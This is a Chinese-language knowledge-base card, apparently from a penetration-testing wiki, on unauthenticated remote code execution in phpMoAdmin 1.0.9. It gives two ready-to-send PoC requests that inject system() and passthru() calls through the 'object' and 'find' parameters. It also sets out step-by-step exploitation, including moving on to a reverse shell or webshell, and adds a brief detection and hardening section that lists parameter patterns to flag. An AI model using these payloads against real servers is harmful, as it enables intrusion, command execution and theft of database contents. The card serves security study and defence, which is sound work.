---
id: web-php-rce-phpmoadmin-1-0-9-object-find-param-code-eval-rce
title: phpMoAdmin 1.0.9 未授权 RCE：POST object=1;system(...)// 与 listRows 的 find=array();passthru(...);exit; 两条公开 payload 把参数拼进 PHP 代码求值
type: scenario
domain: web
path: web/php/rce
technique: phpmoadmin-object-find-param-php-code-eval-rce
tags:
- php
- rce
- phpmoadmin
- mongodb
- eval
- unauthenticated
- webadmin
- payload
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1378
  verified_at: '2026-12-18T19:56:39+08:00'
  notes: 已对照原文与截图核对：/mongoadmin/ 入口、getStats 返回版本（phpMoAdmin 1.0.9/mongo 3.0.15/php 5.5.9）、POST object=1;system('whoami');// 与 GET listRows&find=array();passthru("whoami");exit; 两条 payload 均与截图一致；dedup 复查无同产品同链候选（仅其它 PHP RCE 为 related）；原文未给出受影响版本区间，getStats 自报 1.0.9 属目标环境版本，affected_versions 已清除。
url: /docs/web/php/rce/web-php-rce-phpmoadmin-1-0-9-object-find-param-code-eval-rce/
draft: false
kb_aliases:
- phpMoAdmin RCE
- phpmoadmin 1.0.9
- mongoadmin RCE
- MongoAdmin 未授权命令执行
- listRows find passthru
- object=1;system whoami
---

## 一句话结论

phpMoAdmin 1.0.9（MongoDB 的 PHP Web 管理界面，常挂在 `/mongoadmin/` 或 `/moadmin/`）无需登录，其请求参数被直接拼进 PHP 代码求值：向 `index.php` 提交 `object=1;system('whoami');//`，或 GET `index.php?collection=admin&action=listRows&find=array();passthru("whoami");exit;`，即可在服务器上执行任意 PHP/系统命令（原文在 /mongoadmin/ 上用两条公开 payload 顺利 getshell）。

## 原理

- **攻击面**：phpMoAdmin 是单文件式 MongoDB 管理 Web 端，默认无认证。原文先访问 `/robots.txt` 发现 `Disallow: /mongoadmin/`，打开后请求 `index.php?action=getStats` 读到版本（phpMoAdmin 1.0.9、mongo 3.0.15、PHP 5.5.9）。
- **参数拼进 PHP 代码求值**：从两条 payload 的语法即可看出 `object`、`find` 参数会被拼接进 PHP 代码后执行（`eval`/`create_function` 一类 sink）：
  - `object=1;system('whoami');//`：用 `1;` 结束原表达式，追加 `system(...)`，`//` 注释掉剩余代码；
  - `find=array();passthru("whoami");exit;`：`find` 本应是 PHP 数组表达式，这里先写 `array();` 再追加 `passthru(...)`；
- **为什么成立**：应用对这两个参数不做任何过滤/类型约束就直接当 PHP 代码 eval；接口无鉴权，直接 POST/GET 即可。攻击成功后即可以 Web 进程权限执行命令（原文 "顺利 getshell"）。

## 触发条件

- 目标部署了 phpMoAdmin 1.0.9（旧版）且 Web 可访问（`/mongoadmin/`、`/moadmin/`、`/phpmoadmin/` 等）。
- 无认证保护或可直接访问管理界面。
- PHP 允许 eval（默认）；PHP 版本旧（原文 5.5.9）。
- 参数经 GET/POST 可控，无需 CSRF/会话。

## 利用步骤

1. 目录扫描/robots.txt 发现 `/mongoadmin/` 等入口。
2. 请求 `index.php?action=getStats` 确认 `phpMoAdmin: 1.0.9` 版本。
3. 发送两条已知 payload 之一执行命令（`whoami` 验证 → 换反弹 shell / 写 webshell）。
4. 以 Web 进程权限继续（读 Mongo 数据、翻配置文件等）。

## PoC

```http
POST /mongoadmin/index.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

object=1;system('whoami');//
```

```http
GET /mongoadmin/index.php?collection=admin&action=listRows&find=array();passthru("whoami");exit; HTTP/1.1
Host: target
```

```text
# 版本确认
GET /mongoadmin/index.php?action=getStats  ->  phpMoAdmin: 1.0.9 / mongo: 3.0.15 / php: 5.5.9
```

## 变体与关联

- 变体：命令函数可换 `system`/`passthru`/`shell_exec`/`exec`；把 `whoami` 换成反弹 shell 一行。
- 关联：其他「旧版 MongoDB/数据库 WebAdmin 未授权 RCE」类场景；通用 PHP eval 注入见 web/php/rce 同类卡。
- 边界：phpMoAdmin 新版本或加认证后失效；`disable_functions` 禁掉相关函数时需换 PHP 层执行（如写文件）；（原文只引用了公开 payload，未做源码级分析，机理按 payload 语法与公开资料概括，confidence medium）。

## 检测与防御

- 移除/封锁 phpMoAdmin 等数据库 Web 管理端对外访问；必须保留时加 HTTP 认证与来源 IP 限制、升级版本。
- 检测：请求参数 `object`、`find` 中出现 `;`/`(`/`system`/`passthru`/`eval`/`//` 等代码特征；对 `/mongoadmin/`、`action=listRows`、`action=getStats` 的访问日志告警。
- 加固：`disable_functions` 限制命令函数；数据库端口只对本机开放，Web 管理端仅内网可达。
